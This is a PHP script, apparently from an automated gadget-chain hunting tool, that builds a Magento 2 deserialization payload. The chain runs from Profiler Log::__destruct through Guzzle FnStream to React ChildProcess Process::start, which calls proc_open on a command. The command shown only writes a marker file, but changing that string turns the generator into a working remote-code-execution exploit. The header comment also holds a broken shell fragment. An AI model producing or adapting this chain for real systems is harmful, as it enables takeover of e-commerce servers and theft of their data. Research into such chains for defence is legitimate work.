<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: rce-log-echo-fnstream
 * chain: RCE-02: Magento\Framework\ObjectManager\Profiler\Log::__destruct() -> display() -> echo $item->getClass() -> FnStream::__toString() -> call_user_func() -> React\ChildProcess\Process::start() -> proc_open() set -u ROOT=$(
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-log-echo-fnstream.php > payload.ser
 */

namespace Magento\Framework\ObjectManager\Profiler {
#[\AllowDynamicProperties]
class Log {
    public $currentItem;
    public $data;
    public $roots;
    public $used;
    public $stats;
}
}

namespace Magento\Framework\ObjectManager\Profiler\Tree {
#[\AllowDynamicProperties]
class Item {
    public $class;
    public $parent;
    public $hash;
    public $children;
}
}

namespace GuzzleHttp\Stream {
#[\AllowDynamicProperties]
class FnStream {
    public $methods;
    public $_fn___toString;
}
}

namespace React\ChildProcess {
#[\AllowDynamicProperties]
class Process {
    public $listeners;
    public $onceListeners;
    public $stdin;
    public $stdout;
    public $stderr;
    public $pipes;
    public $cmd;
    public $cwd;
    public $env;
    public $fds;
    public $enhanceSigchildCompatibility;
    public $sigchildPipe;
    public $process;
    public $status;
    public $exitCode;
    public $fallbackExitCode;
    public $stopSignal;
    public $termSignal;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Magento\\Framework\\ObjectManager\\Profiler\\Log'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00currentItem", "\x00*\x00data", "\x00*\x00roots", "\x00*\x00used", "\x00*\x00stats"];
setp($v1, "currentItem", null);
setp($v1, "data", []);
$v5 = (new \ReflectionClass('Magento\\Framework\\ObjectManager\\Profiler\\Tree\\Item'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00class", "\x00*\x00parent", "\x00*\x00hash", "\x00*\x00children"];
$v6 = (new \ReflectionClass('GuzzleHttp\\Stream\\FnStream'))->newInstanceWithoutConstructor();
$v6->__props = ["\x00GuzzleHttp\\Stream\\FnStream\x00methods", "_fn___toString"];
$v8 = [];
$v9 = (new \ReflectionClass('React\\ChildProcess\\Process'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00*\x00listeners", "\x00*\x00onceListeners", "stdin", "stdout", "stderr", "pipes", "\x00React\\ChildProcess\\Process\x00cmd", "\x00React\\ChildProcess\\Process\x00cwd", "\x00React\\ChildProcess\\Process\x00env", "\x00React\\ChildProcess\\Process\x00fds", "\x00React\\ChildProcess\\Process\x00enhanceSigchildCompatibility", "\x00React\\ChildProcess\\Process\x00sigchildPipe", "\x00React\\ChildProcess\\Process\x00process", "\x00React\\ChildProcess\\Process\x00status", "\x00React\\ChildProcess\\Process\x00exitCode", "\x00React\\ChildProcess\\Process\x00fallbackExitCode", "\x00React\\ChildProcess\\Process\x00stopSignal", "\x00React\\ChildProcess\\Process\x00termSignal"];
setp($v9, "listeners", []);
setp($v9, "onceListeners", []);
setp($v9, "stdin", null);
setp($v9, "stdout", null);
setp($v9, "stderr", null);
setp($v9, "pipes", []);
setp($v9, "cmd", "printf HUNT_RCE_magento2log > /data/phpggc-hunt/projects/magento2/exh/work/rce-log-echo-fnstream.txt");
setp($v9, "cwd", null);
setp($v9, "env", null);
setp($v9, "fds", [0 => [0 => "pipe", 1 => "r"], 1 => [0 => "pipe", 1 => "w"], 2 => [0 => "pipe", 1 => "w"]]);
setp($v9, "enhanceSigchildCompatibility", false);
setp($v9, "sigchildPipe", null);
setp($v9, "process", null);
setp($v9, "status", null);
setp($v9, "exitCode", null);
setp($v9, "fallbackExitCode", null);
setp($v9, "stopSignal", null);
setp($v9, "termSignal", null);
$v8[0] = $v9;
$v8[1] = "start";
setp($v6, "methods", ["__toString" => $v8]);
$v38 = [];
$v38[0] = $v9;
$v38[1] = "start";
setp($v6, "_fn___toString", $v38);
setp($v5, "class", $v6);
setp($v5, "parent", null);
setp($v5, "hash", "exh");
setp($v5, "children", []);
setp($v1, "roots", [0 => $v5]);
setp($v1, "used", []);
setp($v1, "stats", ["total" => 1, "used" => 0, "unused" => 1]);

echo hunt_ws($v1);
}
